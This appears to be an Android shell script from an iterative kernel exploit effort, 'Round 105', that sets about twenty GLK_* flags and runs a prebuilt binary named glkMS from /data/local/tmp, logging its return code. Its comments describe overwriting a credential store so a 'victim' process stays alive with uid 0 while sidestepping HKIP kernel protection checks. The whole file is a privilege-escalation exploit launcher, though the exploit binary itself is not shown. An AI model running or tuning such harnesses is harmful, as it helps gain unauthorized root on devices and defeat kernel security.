#!/system/bin/sh
# Round 105: the 搂97 configuration minus GLK_GID_COMMIT.
# 搂97 proved this recipe lands the cred store (the victim reached HKIP's gid
# branch).  Dropping the post-swap commit removes the only prepare_creds() caller,
# so the gid branch should never be evaluated and the victim should stay alive
# with uid 0.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_GHOST_DISARM=1
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMS --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r113.log 2>&1
echo "rc=$?" > /data/local/tmp/l5_r113.rc
sync
